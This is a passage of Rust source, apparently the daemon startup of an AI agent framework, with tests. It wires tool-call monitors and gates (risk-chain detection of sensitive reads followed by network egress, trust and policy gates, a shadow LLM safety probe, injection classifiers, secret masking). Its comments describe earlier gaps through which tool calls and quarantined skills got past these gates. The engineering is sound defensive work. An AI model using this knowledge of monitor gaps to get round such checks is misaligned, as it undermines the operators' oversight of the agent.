            zeph_tools::AuditLogger::from_config(&config.tools.audit, daemon_runtime_ctx.tui_mode)
                .await
    {
        let logger = std::sync::Arc::new(logger);
        shell_executor = shell_executor.with_audit(std::sync::Arc::clone(&logger));
        scrape_executor = scrape_executor.with_audit(std::sync::Arc::clone(&logger));
        if let Some(w) = web_search_executor.take() {
            web_search_executor = Some(w.with_audit(std::sync::Arc::clone(&logger)));
        }
        daemon_audit_logger = Some(logger);
    }
    // #6578/#6561: wire the multi-step shell attack-chain detector, matching src/runner.rs's
    // `agent_setup::build_tool_setup` — previously only the CLI/TUI path constructed a
    // `RiskChainAccumulator`, so the daemon's `ShellExecutor` silently skipped the
    // `SensitiveRead` -> `NetworkEgress` chain check entirely. Passes `trajectory_signal_queue`
    // (created above) so a chain split across turns still reaches `TrajectorySentinel`/MAGE.
    // The daemon runs one agent per process (not multi-session), so a single instance for the
    // process lifetime is correct here — unlike ACP/serve (#6588), no per-session rebuild needed.
    let (shell_executor, risk_chain_accumulator) = agent_setup::wire_risk_chain(
        shell_executor,
        std::sync::Arc::clone(&trajectory_signal_queue),
        &config.tools.shell,
    );
    let file_executor = zeph_tools::FileExecutor::new(
        config
            .tools
            .shell
            .allowed_paths
            .iter()
            .map(PathBuf::from)
            .collect(),
    );
    let mcp_manager_builder = crate::bootstrap::create_mcp_manager_with_vault(
        config,
        daemon_runtime_ctx.suppress_stderr(),
        app.age_vault_arc(),
    )
    .with_status_tx(status_tx.clone());
    let mcp_manager_builder = crate::bootstrap::wire_trust_calibration(
        mcp_manager_builder,
        config,
        Some(memory.sqlite().pool()),
    )
    .await;
    let mcp_manager = std::sync::Arc::new(mcp_manager_builder);
    // Safe-mode gate (#6031): daemon had no prior bare-mode gate on MCP connections either —
    // this is a fresh gate, mirroring `agent_setup::build_tool_setup`'s runner-path gate.
    let (mcp_tools, _mcp_outcomes) = if config.cli.safe_mode {
        (Vec::new(), Vec::new())
    } else {
        mcp_manager.connect_all().await
    };
    let mcp_tool_rx = crate::agent_setup::start_mcp_tool_refresh(
        &mcp_manager,
        Some(&task_supervisor),
        !config.cli.safe_mode,
    );
    crate::agent_setup::start_mcp_oauth_connect(
        &mcp_manager,
        &task_supervisor,
        config,
        crate::agent_setup::OAuthStartup::Connect,
    );
    // Retain a reference for explicit pre-shutdown so child processes are killed while the
    // tokio runtime is still live (fixes #2693: ChildWithCleanup::drop races with shutdown).
    let shutdown_mcp_manager = std::sync::Arc::clone(&mcp_manager);
    let (mcp_tool_list, mcp_tool_reader) = zeph_mcp::McpToolList::new(mcp_tools.clone());
    let mcp_ids_handle = mcp_tool_list.ids_handle();
    let mut mcp_executor = zeph_mcp::McpToolExecutor::new(mcp_manager.clone(), mcp_tool_reader);
    if config.cli.no_mcp_media {
        tracing::info!("--no-mcp-media: MCP image passthrough disabled for this session");
    } else {
        mcp_executor = mcp_executor
            .with_media(
                std::sync::Arc::new(zeph_sanitizer::MediaSanitizer::new(&config.mcp.media)),
                config.mcp.media.max_images_per_result,
            )
            .with_status_tx(status_tx.clone());
    }
    if let Some(ref logger) = daemon_audit_logger {
        mcp_executor = mcp_executor.with_audit(std::sync::Arc::clone(logger));
    }
    let shell_policy_handle = shell_executor.policy_handle();
    let diagnostics_executor = agent_setup::build_diagnostics_executor(config);
    let clock: std::sync::Arc<dyn zeph_common::ClockSource> =
        std::sync::Arc::new(zeph_common::SystemClock);
    let time_executor = agent_setup::build_time_executor(std::sync::Arc::clone(&clock));
    // #5611: base chain stays ungated here; it is composed with mcp/search/skill_loader/
    // memory/overflow below, then the FULLY composed tree is wrapped in one outermost
    // TrustGateExecutor via `apply_common_tool_gating`, matching runner.rs. Gating only this
    // sub-tree (as before #5611) let tools composed outside it bypass Quarantine/Blocked.
    let base_executor = agent_setup::build_base_executor_chain(
        file_executor,
        shell_executor,
        scrape_executor,
        diagnostics_executor,
        time_executor,
        config
            .tools
            .shell
            .allowed_paths
            .iter()
            .map(PathBuf::from)
            .collect(),
    );
    let base_executor = agent_setup::with_search_executor(base_executor, web_search_executor);
    // Write-time memory-consent gate (issue #6490, MemGhost): the slot is created here and
    // shared with the `Agent` via `with_memory_consent_trust_slot` below.
    let memory_consent_trust_slot: zeph_core::memory_tools::MemoryConsentTrustSlot =
        std::sync::Arc::new(parking_lot::RwLock::new(0u8));
    let memory_executor = {
        let mut e = zeph_core::memory_tools::MemoryToolExecutor::with_validator(
            std::sync::Arc::clone(&memory),
            conversation_id,
            zeph_sanitizer::memory_validation::MemoryWriteValidator::new(
                config.security.memory_validation.clone(),
            ),
        );
        if config.memory.consent_gate.enabled {
            e = e.with_consent_gate(
                std::sync::Arc::clone(&memory_consent_trust_slot),
                zeph_core::memory_tools::parse_consent_trust_level(
                    &config.memory.consent_gate.confirm_threshold,
                ),
            );
        }
        if let Some(ref logger) = daemon_audit_logger {
            e = e.with_audit(std::sync::Arc::clone(logger));
        }
        e = e.with_audit_all(config.memory.consent_gate.audit_all);
        e
    };
    let overflow_executor = zeph_core::overflow_tools::OverflowToolExecutor::new(
        std::sync::Arc::new(memory.sqlite().clone()),
    )
    .with_conversation(conversation_id);
    let (skill_loader_executor, skill_invoke_executor, trust_snapshot, turn_trust_floor) =
        agent_setup::build_skill_executors(&registry);
    // Hoisted out of the composite-executor block below (rather than resolved twice) so it can
    // also be passed to `apply_code_rag_retriever` once the agent exists (#6022: previously the
    // daemon never wired code-RAG retrieval, only the on-demand `search_code` tool).
    let index_provider = app.resolve_index_embed_provider(provider.clone());
    let base_tool: std::sync::Arc<dyn zeph_tools::ErasedToolExecutor> = {
        let base: std::sync::Arc<dyn zeph_tools::ErasedToolExecutor> = std::sync::Arc::new(
            zeph_tools::CompositeExecutor::new(base_executor, mcp_executor),
        );
        if let Some(search_executor) = agent_setup::build_search_code_executor(
            config,
            app.qdrant_ops().cloned(),
            index_provider.clone(),
            memory.sqlite().pool().clone(),
            Some(std::sync::Arc::clone(&mcp_manager)),
        ) {
            std::sync::Arc::new(zeph_tools::CompositeExecutor::new(
                zeph_tools::DynExecutor(base),
                search_executor,
            ))
        } else {
            base
        }
    };
    let inner_executor =
        zeph_tools::DynExecutor(std::sync::Arc::new(zeph_tools::CompositeExecutor::new(
            skill_loader_executor,
            zeph_tools::CompositeExecutor::new(
                skill_invoke_executor,
                zeph_tools::CompositeExecutor::new(
                    memory_executor,
                    zeph_tools::CompositeExecutor::new(
                        overflow_executor,
                        zeph_tools::DynExecutor(base_tool),
                    ),
                ),
            ),
        )));
    // Gate the FULLY composed tree (base chain + mcp + search + skill loader + skill invoke +
    // memory + overflow) behind one outermost TrustGateExecutor, matching runner.rs and ACP
    // (`src/acp.rs`). Previously only the base chain was gated here, so a Quarantined skill
    // could still reach `memory_save` and any MCP-sourced tool.
    let trust_gated = agent_setup::apply_common_tool_gating(
        inner_executor,
        &permission_policy,
        turn_trust_floor.clone(),
        mcp_ids_handle.clone(),
    );
    // #5958: shared trajectory risk slot — written by begin_turn(), read by PolicyGateExecutor.
    // Mirrors src/runner.rs; previously the daemon never created this, so TrajectorySentinel
    // was never wired into the daemon's tool-gate chain or the Agent itself (see below).
    // The signal queue itself was created earlier (before `shell_executor`, for #6561) and is
    // reused here.
    let trajectory_risk_slot: zeph_tools::TrajectoryRiskSlot =
        std::sync::Arc::new(parking_lot::RwLock::new(zeph_tools::RiskLevel::Calm));
    // Wire the same PolicyGateExecutor / AdversarialPolicyGateExecutor stack the CLI
    // path (src/runner.rs) applies around its full tool composite, so declarative
    // (`[tools.policy]`/`[tools.authorization]`) and LLM-based (`[tools.adversarial_policy]`)
    // enforcement covers the daemon (A2A) entry point too — previously tool calls dispatched
    // through the daemon bypassed both gates entirely regardless of config. Wiring order
    // (outermost first): PolicyGateExecutor -> AdversarialPolicyGateExecutor -> TrustGateExecutor
    // -> inner_executor.
    let policy_gate_pieces =
        agent_setup::build_policy_gate_pieces(config, &provider, &app.usage_queue()).await;
    let tool_executor = agent_setup::apply_policy_gate_chain(
        trust_gated,
        &policy_gate_pieces,
        daemon_audit_logger.as_ref(),
        Some((&trajectory_risk_slot, &trajectory_signal_queue)),
        &mcp_ids_handle,
    );

    // Spec 050 F2 (#5913): wrap with ScopedToolExecutor when capability_scopes are configured —
    // mirrors src/runner.rs. The daemon builds one static Agent (no per-session composition
    // like ACP), so `tool_executor` here is already the fully composed tree, and the dead-glob
    // outcome (FR-CG-005/NFR-CG-004) is knowable at startup, before any live session exists —
    // same as runner.rs's CLI process, so this stays a fatal startup error (`return Err`)
    // rather than degrading to the unscoped executor (impl-critic F1: that degradation is
    // fail-OPEN for a security control the operator explicitly enabled, and `capability_scopes`
    // is process-global — a config typo would silently disable scoping for every session).
    let tool_executor = {
        let scopes_cfg = config.security.capability_scopes.clone();
        if scopes_cfg.scopes.is_empty() {
            tool_executor
        } else {
            use zeph_tools::scope::build_scoped_executor;
            match build_scoped_executor(tool_executor, &scopes_cfg) {
                Ok(scoped) => {
                    // #5958: OutOfScope denials feed the trajectory signal queue too, matching
                    // src/runner.rs — otherwise capability-scope violations would be invisible
                    // to TrajectorySentinel's risk escalation.
                    let scoped =
                        scoped.with_signal_queue(std::sync::Arc::clone(&trajectory_signal_queue));
                    zeph_tools::DynExecutor(std::sync::Arc::new(scoped))
                }
                Err(e) => {
                    return Err(anyhow::anyhow!("capability_scopes: {e}"));
                }
            }
        }
    };

    // Spec 050 Phase 2 (#5913): wrap with ShadowProbeExecutor when shadow_sentinel.enabled =
    // true — mirrors src/runner.rs. Wiring order: ScopedToolExecutor -> ShadowProbeExecutor ->
    // PolicyGateExecutor -> AdversarialPolicyGateExecutor -> TrustGateExecutor -> composite.
    let (tool_executor, shadow_sentinel_arc) = {
        let sentinel_cfg = &config.security.shadow_sentinel;
        if sentinel_cfg.enabled {
            let pool = memory.sqlite().pool().clone();
            let probe_provider = if sentinel_cfg.probe_provider.is_empty() {
                provider.clone()
            } else {
                match crate::bootstrap::create_named_provider(
                    sentinel_cfg.probe_provider.as_str(),
                    config,
                ) {
                    Ok(p) => p,
                    Err(e) => {
                        tracing::warn!(
                            provider = %sentinel_cfg.probe_provider,
                            error = %e,
                            "shadow_sentinel probe provider resolution failed, using primary"
                        );
                        provider.clone()
                    }
                }
            };
            // #5437 round-3 style masking: the probe's own prompt embeds already-unmasked tool
            // args (see runner.rs's identical rationale), so every `.chat()` call this provider
            // makes must re-mask before the request leaves the process.
            let probe_provider = match app.secret_registry() {
                Some(registry) => probe_provider
                    .masked(registry as std::sync::Arc<dyn zeph_llm::masking::OutboundMasker>),
                None => probe_provider,
            };
            let llm_probe = zeph_core::agent::shadow_sentinel::LlmSafetyProbe::new(
                std::sync::Arc::new(app.background_metered(probe_provider)),
                sentinel_cfg.probe_timeout_ms,
                sentinel_cfg.deny_on_timeout,
            );
            let store = zeph_core::agent::shadow_sentinel::ShadowEventStore::new(pool);
            let sentinel = std::sync::Arc::new(
                zeph_core::agent::shadow_sentinel::ShadowSentinel::new(
                    store,
                    Box::new(llm_probe),
                    sentinel_cfg.clone(),
                    conversation_id.0.to_string(),
                )
                .with_mcp_tool_ids(mcp_ids_handle.clone()),
            );
            let turn_number = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(0));
            let risk_level = std::sync::Arc::new(parking_lot::RwLock::new("calm".to_owned()));
            let probe_gate: std::sync::Arc<dyn zeph_tools::ProbeGate> =
                std::sync::Arc::new(crate::runner::ShadowSentinelProbeGateAdapter {
                    sentinel: std::sync::Arc::clone(&sentinel),
                });
            let shadow_exec = zeph_tools::ShadowProbeExecutor::new(
                tool_executor,
                probe_gate,
                turn_number,
                risk_level,
            );
            tracing::info!("security.shadow_sentinel: ShadowProbeExecutor wired (daemon)");
            (
                zeph_tools::DynExecutor(std::sync::Arc::new(shadow_exec)),
                Some(sentinel),
            )
        } else {
            (tool_executor, None)
        }
    };
    let mcp_embed_provider = {
        let discovery = &config.mcp.tool_discovery;
        if discovery.embedding_provider.is_empty() {
            provider.clone()
        } else {
            match crate::bootstrap::create_named_provider(&discovery.embedding_provider, config) {
                Ok(p) => {
                    tracing::info!(
                        provider = %discovery.embedding_provider,
                        "Using dedicated embed provider for MCP registry"
                    );
                    app.meter_embeddings(p)
                }
                Err(e) => {
                    tracing::warn!(
                        provider = %discovery.embedding_provider,
                        "MCP registry embedding_provider resolution failed, using main provider: {e:#}"
                    );
                    provider.clone()
                }
            }
        }
    };
    let mcp_registry = create_mcp_registry(
        config,
        &mcp_embed_provider,
        &mcp_tools,
        &embed_model,
        app.qdrant_ops(),
    )
    .await;

    let watchers = {
        let sup_arc = std::sync::Arc::new(task_supervisor.clone());
        app.build_watchers(&sup_arc)
    };
    let _skill_watcher = watchers.skill_watcher;
    let reload_rx = watchers.skill_reload_rx.into_inner();
    let _config_watcher = watchers.config_watcher;
    let config_reload_rx = watchers.config_reload_rx.into_inner();
    let skill_paths = app.skill_paths_for_registry();
    let plugin_dirs_supplier = app.plugin_dirs_supplier();
    let config_path_owned = app.config_path().to_owned();
    let session_config = zeph_core::AgentSessionConfig::from_config(config, budget_tokens);
    // #5450: built here, where the full `Config` is still in scope — mirrors
    // `src/runner.rs`'s CLI-path snapshot construction, so the daemon's agent gets a populated
    // `provider_pool` too (previously left empty, breaking `resolve_background_provider`).
    let provider_config_snapshot = agent_setup::build_provider_config_snapshot(config);

    let (loopback_channel, loopback_handle) = daemon_channel(config);
    let (loopback_channel, daemon_input) = daemon_io(
        loopback_channel,
        loopback_handle.output_rx,
        &task_supervisor,
    );

    // Pre-resolve RL embed dim before embedding_provider is moved into the agent builder.
    let rl_embed_dim_resolved = if config.skills.rl_routing_enabled {
        Some(
            crate::runner::resolve_rl_embed_dim(
                &config.skills,
                &embedding_provider,
                config.timeouts.embedding_seconds,
            )
            .await,
        )
    } else {
        None
    };

    // #6574: typed-page CAM fidelity enforcement, matching src/runner.rs — previously only the
    // CLI/TUI path built `TypedPagesState`, so the daemon's compaction pipeline silently skipped
    // invariant enforcement/audit even when `[memory.compression.typed_pages] enabled = true`.
    let typed_pages_state =
        agent_setup::build_typed_pages_state(config, Some(&task_supervisor)).await;

    let deps = BuildDaemonAgentDeps {
        config,
        provider: provider.clone(),
        embedding_provider,
        registry,
        matcher,
        tool_executor,
        session_config,
        skill_paths,
        reload_rx,
        plugin_dirs_supplier,
        memory: std::sync::Arc::clone(&memory),
        conversation_id,
        shutdown_rx: shutdown_rx.clone(),
        config_path: config_path_owned,
        config_reload_rx,
        shell_policy_handle,
        mcp_tools,
        mcp_registry,
        mcp_tool_rx,
        task_supervisor: std::sync::Arc::new(task_supervisor.clone()),
        mcp_manager,
        provider_config_snapshot,
        trust_snapshot,
        turn_trust_floor,
        clock,
    };
    let agent = Box::pin(build_daemon_agent(deps, loopback_channel))
        .await
        .with_session_usage_queue(app.usage_queue());

    // Security-relevant AgentBuilder setters — risk-chain accumulator (#6578), MAGE
    // trajectory-risk gate (#6579), typed-page CAM fidelity (#6574), trajectory risk
    // slot/signal queue/config (spec 050 Invariant 2), write-time memory-consent trust slot
    // (#6490), ShadowSentinel (spec 050 Phase 2), VIGIL, hooks, the MCP tool-list writer
    // (#7075), and (when `classifiers` is enabled) the ML injection classifier +
    // enforcement mode — shared with src/runner.rs/src/acp.rs/src/serve/agent_factory.rs via
    // one call site so these controls cannot silently drop out of sync across entry points
    // again (#6581).
    let agent = agent_setup::apply_security_pipeline(
        agent,
        agent_setup::SecurityWiringInputs {
            risk_chain_accumulator,
            mage_accumulator_config: config.memory.shadow_memory.clone(),
            typed_pages_state,
            trajectory_risk_slot,
            trajectory_signal_queue,
            trajectory_config: config.security.trajectory.clone(),
            memory_consent_trust_slot,
            shadow_sentinel: shadow_sentinel_arc,
            vigil_config: config.security.vigil.clone(),
            hooks_config: (!config.cli.safe_mode).then(|| config.hooks.clone()),
            mcp_tool_list,
            #[cfg(feature = "classifiers")]
            classifiers_config: config.classifiers.clone(),
            llm_classifier: app.build_feedback_classifier(&provider),
        },
    );

    // #6022: wire code-RAG retrieval (static repo-map/IndexMcpServer injection plus automatic
    // per-turn code-context retrieval) — mirrors src/runner.rs. Previously the daemon only
    // wired the on-demand `search_code` tool (above), never the automatic injection path.
    let agent = agent_setup::apply_code_retrieval(agent, &config.index);
    let agent = agent_setup::apply_code_rag_retriever(
        agent,
        &config.index,
        app.qdrant_ops().cloned(),
        index_provider,
        memory.sqlite().pool().clone(),
    );

    let exit_audit_logger = daemon_audit_logger.clone();
    let agent = if let Some(logger) = daemon_audit_logger {
        agent.with_audit_logger(logger)
    } else {
        agent
    };

    // SkillOrchestra: load persisted RL routing head weights if enabled.
    let agent = if let Some(dim) = rl_embed_dim_resolved {
        let head = crate::runner::load_rl_head(&memory)
            .await
            .unwrap_or_else(|| {
                // Cold start: no persisted weights yet, initialize a fresh head.
                tracing::info!(dim, "rl_head: cold start, initializing fresh routing head");
                zeph_skills::rl_head::RoutingHead::new(dim)
            });
        agent.with_rl_head(head)
    } else {
        agent
    };

    // Wire tool dependency graph if enabled (#2024).
    let agent = if config.tools.dependencies.enabled && !config.tools.dependencies.rules.is_empty()
    {
        let graph = zeph_tools::ToolDependencyGraph::new(config.tools.dependencies.rules.clone());
        let always_on: std::collections::HashSet<String> =
            config.agent.tool_filter.always_on.iter().cloned().collect();
        agent
            .with_tool_dependency_graph(graph, always_on)
            .with_dependency_config(config.tools.dependencies.clone())
    } else {
        agent
    };

    let summary_provider = app.build_summary_provider();
    let agent = if let Some(sp) = summary_provider {
        agent.with_summary_provider(sp)
    } else {
        agent
    };
    let probe_provider = app
        .build_probe_provider()
        .map(crate::bootstrap::UnmeteredProvider::billed_by_agent);
    let agent = if let Some(pp) = probe_provider {
        agent.with_probe_provider(pp)
    } else {
        agent
    };
    let planner_provider = app
        .build_planner_provider()
        .map(crate::bootstrap::UnmeteredProvider::billed_by_agent);
    let agent = if let Some(pp) = planner_provider {
        agent.with_planner_provider(pp)
    } else {
        agent
    };
    let verify_provider = app
        .build_verify_provider()
        .map(crate::bootstrap::UnmeteredProvider::billed_by_agent);
    let agent = if let Some(vp) = verify_provider {
        agent.with_verify_provider(vp)
    } else {
        agent
    };
    let ensemble_members = app.build_ensemble_members();
    let agent = agent.with_ensemble_members(ensemble_members);
    let orchestrator_provider = app
        .build_orchestrator_provider()
        .map(crate::bootstrap::UnmeteredProvider::billed_by_agent);
    let agent = if let Some(op) = orchestrator_provider {
        agent.with_orchestrator_provider(op)
    } else {
        agent
    };
    let predicate_provider = app
        .build_predicate_provider()
        .map(crate::bootstrap::UnmeteredProvider::billed_by_agent);
    let agent = if let Some(pp) = predicate_provider {
        agent.with_predicate_provider(pp)
    } else {
        agent
    };
    let agent = agent_setup::apply_topology_advisor(agent, app.build_topology_advisor());
    let agent = agent_setup::apply_quarantine_provider(agent, app.build_quarantine_provider()?);
    let agent = agent_setup::apply_guardrail(agent, app.build_guardrail_provider()?);
    #[cfg(feature = "classifiers")]
    let agent = agent_setup::apply_three_class_classifier(agent, config);
    #[cfg(feature = "classifiers")]
    let agent = agent_setup::apply_pii_classifier(agent, config);
    #[cfg(feature = "classifiers")]
    let agent = agent_setup::apply_pii_ner_classifier(agent, config);
    let agent = agent_setup::apply_causal_analyzer_with_cfg(
        agent,
        provider.clone(),
        app.build_causal_ipi_provider()?,
        &config.security.causal_ipi,
        app.secret_registry().as_ref(),
    );
    let agent = agent_setup::apply_nli_sanitizer_with_cfg(
        agent,
        provider.clone(),
        app.build_nli_provider()?,
        &config.security.content_isolation.nli,
        app.secret_registry().as_ref(),
    );

    let judge_provider = app
        .build_judge_provider()
        .map(crate::bootstrap::UnmeteredProvider::billed_by_agent);
    let agent = if let Some(jp) = judge_provider {
        agent.with_judge_provider(jp)
    } else {
        agent
    };
    // #5437 round-3: apply_secret_masking must run after every with_*_provider call above —
    // it retroactively wraps each already-set AnyProvider field via AnyProvider::masked so
    // masking is structural, not per-call-site. judge_provider is the last provider setter in
    // this chain, so secret masking is wired here, not earlier alongside the other classifiers.
    let agent = agent_setup::apply_secret_masking(agent, app.secret_registry());

    let agent = agent_setup::apply_cost_tracker(agent, config);

    let agent = if config.tools.anomaly.enabled {
        agent.with_anomaly_detector(zeph_tools::AnomalyDetector::new(
            config.tools.anomaly.window_size,
            config.tools.anomaly.error_threshold.get(),
            config.tools.anomaly.critical_threshold.get(),
        ))
    } else {
        agent
    };

    let mut agent = agent.with_document_config(config.memory.documents.clone());

    // #5951: wire the self-check quality pipeline, matching src/runner.rs.
    agent = agent.with_quality_pipeline(agent_setup::build_quality_pipeline(
        config,
        &provider,
        app.secret_registry().as_ref(),
    ));

    // #5566: daemon mode (the process that actually serves `[gateway]` long-lived, since
    // `spawn_gateway_server` only forwards webhooks into an already-built agent) never wired
    // `[debug]`, unlike the CLI (src/runner.rs) and ACP (src/acp.rs) agent-construction paths.
    if config.debug.enabled {
        agent = agent_setup::apply_debug_dumper(
            agent,
            config.debug.output_dir.as_path(),
            config.debug.format,
            config.debug.include_raw_images,
        )
        .0;
    }

    agent.load_history().await?;
    agent
        .check_vector_store_health(config.memory.vector_backend.as_str())
        .await;

    let a2a_sanitizer = zeph_core::ContentSanitizer::new(&config.security.content_isolation);
    #[cfg(feature = "gateway")]
    let gateway_input_tx = config
        .gateway
        .enabled
        .then(|| daemon_input.unanswered_sender(&task_supervisor));
    let ibct_keys = resolve_ibct_keys(config, app.vault()).await?;
    spawn_a2a_server(
        config,
        shutdown_rx.clone(),
        daemon_input,
        a2a_sanitizer,
        Some(task_supervisor.clone()),
        &provider,
        ibct_keys,
    );

    #[cfg(feature = "gateway")]
    if let Some(gateway_input_tx) = gateway_input_tx {
        spawn_gateway_server(
            config,
            shutdown_rx.clone(),
            gateway_input_tx,
            // Daemon mode has no MetricsSnapshot watch channel — skip Prometheus sync.
            #[cfg(feature = "prometheus")]
            None,
            Some(&task_supervisor),
        );
    }

    let mut supervisor = DaemonSupervisor::new(&config.daemon, shutdown_rx.clone());

    let shutdown_tx_signal = shutdown_tx.clone();
    let signal_fut = async move {
        #[cfg(unix)]
        {
            let mut sigterm =
                tokio::signal::unix::signal(tokio::signal::unix::SignalKind::terminate())
                    .expect("failed to register SIGTERM handler");
            tokio::select! {
                _ = tokio::signal::ctrl_c() => {
                    tracing::info!("received Ctrl-C, initiating daemon shutdown");
                }
                _ = sigterm.recv() => {
                    tracing::info!("received SIGTERM, initiating daemon shutdown");
                }
            }
        }
        #[cfg(not(unix))]
        {
            let _ = tokio::signal::ctrl_c().await;
            tracing::info!("received Ctrl-C, initiating daemon shutdown");
        }
        let _ = shutdown_tx_signal.send(true);
    };
    let signal_cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(signal_fut)));
    task_supervisor.spawn(zeph_common::TaskDescriptor {
        name: "signal_handler",
        restart: zeph_common::RestartPolicy::RunOnce,
        factory: move || {
            let f = signal_cell.lock().take();
            async move {
                if let Some(f) = f {
                    f.await;
                }
            }
        },
    });

    // Spawn a sentinel task for the supervisor to track; agent runs in current task.

    let mut sentinel_rx = shutdown_rx.clone();
    let sentinel = tokio::spawn(async move {
        // EXEMPT(#5143): DaemonSupervisor::add_component requires JoinHandle by API contract
        let _ = sentinel_rx.changed().await;
        Ok(())
    });
    supervisor.add_component(ComponentHandle::new("agent-sentinel", sentinel));

    tokio::select! {
        result = agent.run() => {
            if let Err(e) = result {
                tracing::error!("agent exited with error: {e:#}");
            }
        }
        () = supervisor.run() => {}
    }

    // Explicitly shut down MCP connections before agent.shutdown() so that child processes
    // are killed while the tokio runtime is still active (#2693). The OAuth task goes first so
    // that it does not race with the teardown.
    task_supervisor.abort(crate::agent_setup::MCP_OAUTH_TASK);
    shutdown_mcp_manager.shutdown_all_shared().await;
    agent.shutdown().await;
    crate::exit::release(
        None,
        Some(&task_supervisor),
        std::time::Duration::from_secs(10),
        exit_audit_logger.as_ref(),
    )
    .await;

    // Dropping the guard releases the flock and unlinks the pid file.
    drop(pid_guard);

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    /// #7470: turns nobody reads (webhooks) neither stall the agent once they exceed the output
    /// channel, nor leak into the next A2A request.
    #[tokio::test]
    async fn a2a_request_receives_only_its_own_turn_after_many_webhook_turns() {
        use zeph_a2a::TaskProcessor as _;

        let webhook_turns = 2 * DAEMON_CHANNEL_CAPACITY;
        let mut responses = vec!["webhook-reply".to_owned(); webhook_turns];
        responses.push("a2a-reply".to_owned());
        let supervisor =
            zeph_common::TaskSupervisor::new(tokio_util::sync::CancellationToken::new());
        let (channel, handle) = daemon_channel(&Config::default());
        let (channel, daemon_input) = daemon_io(channel, handle.output_rx, &supervisor);
        let webhooks = daemon_input.unanswered_sender(&supervisor);
        let mut agent = Agent::new(
            zeph_llm::any::AnyProvider::Mock(zeph_llm::mock::MockProvider::with_responses(
                responses,
            )),
            channel,
            zeph_skills::registry::SkillRegistry::empty(),
            None,
            5,
            zeph_tools::ShellExecutor::new(&zeph_tools::ShellConfig::default()),
        );
        let processor = AgentTaskProcessor {
            daemon_input: std::sync::Arc::new(tokio::sync::Mutex::new(daemon_input)),
            sanitizer: zeph_core::ContentSanitizer::new(
                &zeph_core::ContentIsolationConfig::default(),
            ),
            drain_timeout: std::time::Duration::from_secs(5),
        };
        let client = async {
            for i in 0..webhook_turns {
                let message = ChannelMessage {
                    text: format!("webhook {i}"),
                    attachments: vec![],
                    is_guest_context: false,
                    is_from_bot: false,
                    owner_key: None,
                };
                webhooks.send(message).await.unwrap();
            }
            // Every webhook must be queued ahead of the request.
            while webhooks.capacity() < webhooks.max_capacity() {
                tokio::task::yield_now().await;
            }
            let (event_tx, mut events) = mpsc::channel(256);
            processor
                .process("task".into(), zeph_a2a::Message::user_text("hi"), event_tx)
                .await
                .unwrap();
            let mut reply = String::new();
            while let Some(event) = events.recv().await {
                if let zeph_a2a::ProcessorEvent::ArtifactChunk { text, .. } = event {
                    reply.push_str(&text);
                }
            }
            reply
        };

        let reply = tokio::select! {
            _ = Box::pin(agent.run()) => panic!("agent ended"),
            reply = tokio::time::timeout(std::time::Duration::from_secs(60), client) => reply,
        };

        assert_eq!(reply.expect("the agent stalled"), "a2a-reply");
    }

    /// #7483: the daemon applies `[execution] default_env`.
    #[tokio::test]
    async fn daemon_shell_applies_the_default_execution_environment() {
        use crate::agent_setup::execution_fixture as fixture;
        use zeph_tools::executor::ToolExecutor;

        let mut config = Config::load(std::path::Path::new("/nonexistent")).unwrap();
        let _dir = fixture::set_default_environment(&mut config);
        let supervisor =
            zeph_common::TaskSupervisor::new(tokio_util::sync::CancellationToken::new());
        let shell = daemon_shell_executor(
            &config,
            zeph_tools::PermissionPolicy::default().with_autonomy(zeph_tools::AutonomyLevel::Full),
            &supervisor,
        )
        .unwrap();

        fixture::assert_ran_in_default_environment(
            shell.execute_tool_call(&fixture::probe_call()).await,
        );
    }
    use std::assert_matches;
    use zeph_config::channels::A2aServerConfig;
    use zeph_config::providers::{ProviderEntry, ProviderKind, SttConfig};
    use zeph_llm::any::AnyProvider;
    use zeph_llm::mock::MockProvider;

    fn mock_provider() -> AnyProvider {
        AnyProvider::Mock(MockProvider::default())
    }

    /// #7386: notices and status updates reach the log, and the drain ends with its senders.
    #[tokio::test]
    #[tracing_test::traced_test]
    async fn status_channel_is_drained_into_the_log() {
        let (tx, rx) = zeph_llm::status::status_channel(zeph_llm::status::StatusSource::Mcp);
        tx.urgent_notice("Open https://auth.example/authorize")
            .unwrap();
        tx.set("Connecting to MCP server").unwrap();
        drop(tx);

        crate::log_status_events(rx, "daemon").await;

        assert!(logs_contain("Open https://auth.example/authorize"));
        assert!(logs_contain("Connecting to MCP server"));
    }

    fn config_with_a2a(advertise_files: bool) -> Config {
        Config {
            a2a: A2aServerConfig {
                advertise_files,
                ..A2aServerConfig::default()
            },
            ..Config::default()
        }
    }

    /// Build a config that has an STT provider entry wired up, so `stt_provider_entry()` returns `Some`.
    fn config_with_stt(advertise_files: bool) -> Config {
        let mut cfg = config_with_a2a(advertise_files);
        cfg.llm.providers = vec![ProviderEntry {
            name: Some("stt-provider".into()),
            provider_type: ProviderKind::Ollama,
            stt_model: Some("whisper".into()),
            ..ProviderEntry::default()
        }];
        cfg.llm.stt = Some(SttConfig {
            provider: "stt-provider".into(),
            language: "en".into(),
        });
        cfg
    }

    // --- build_daemon_agent (#5819) ---

    async fn make_daemon_test_memory() -> std::sync::Arc<zeph_memory::semantic::SemanticMemory> {
        std::sync::Arc::new(
            zeph_memory::semantic::SemanticMemory::new(
                ":memory:",
                "http://127.0.0.1:1",
                None,
                mock_provider(),
                "test-model",
            )
            .await
            .unwrap(),
        )
    }

    fn build_daemon_agent_test_embed_fn(text: &str) -> zeph_skills::matcher::EmbedFuture {
        let _ = text;
        Box::pin(async { Ok(vec![1.0_f32, 0.0]) })
    }

    /// #7111/#7126: `build_daemon_agent` must subscribe the agent to MCP tool-list changes for
    /// every server and run its background tasks on the daemon supervisor.
    #[tokio::test]
    async fn build_daemon_agent_wires_mcp_tool_refresh_and_task_supervisor() {
        let memory = make_daemon_test_memory().await;
        let conversation_id = memory.sqlite().create_conversation().await.unwrap();
        let config = Config::default();
        let (_reload_tx, reload_rx) = tokio::sync::mpsc::channel(1);
        let (_config_reload_tx, config_reload_rx) = tokio::sync::mpsc::channel(1);
        let (_shutdown_tx, shutdown_rx) = watch::channel(false);
        let mcp_manager = std::sync::Arc::new(crate::bootstrap::create_mcp_manager_with_vault(
            &config, false, None,
        ));
        let supervisor = std::sync::Arc::new(zeph_common::TaskSupervisor::new(
            tokio_util::sync::CancellationToken::new(),
        ));

        let deps = BuildDaemonAgentDeps {
            config: &config,
            provider: mock_provider(),
            embedding_provider: mock_provider(),
            registry: std::sync::Arc::new(RwLock::new(
                zeph_skills::registry::SkillRegistry::empty(),
            )),
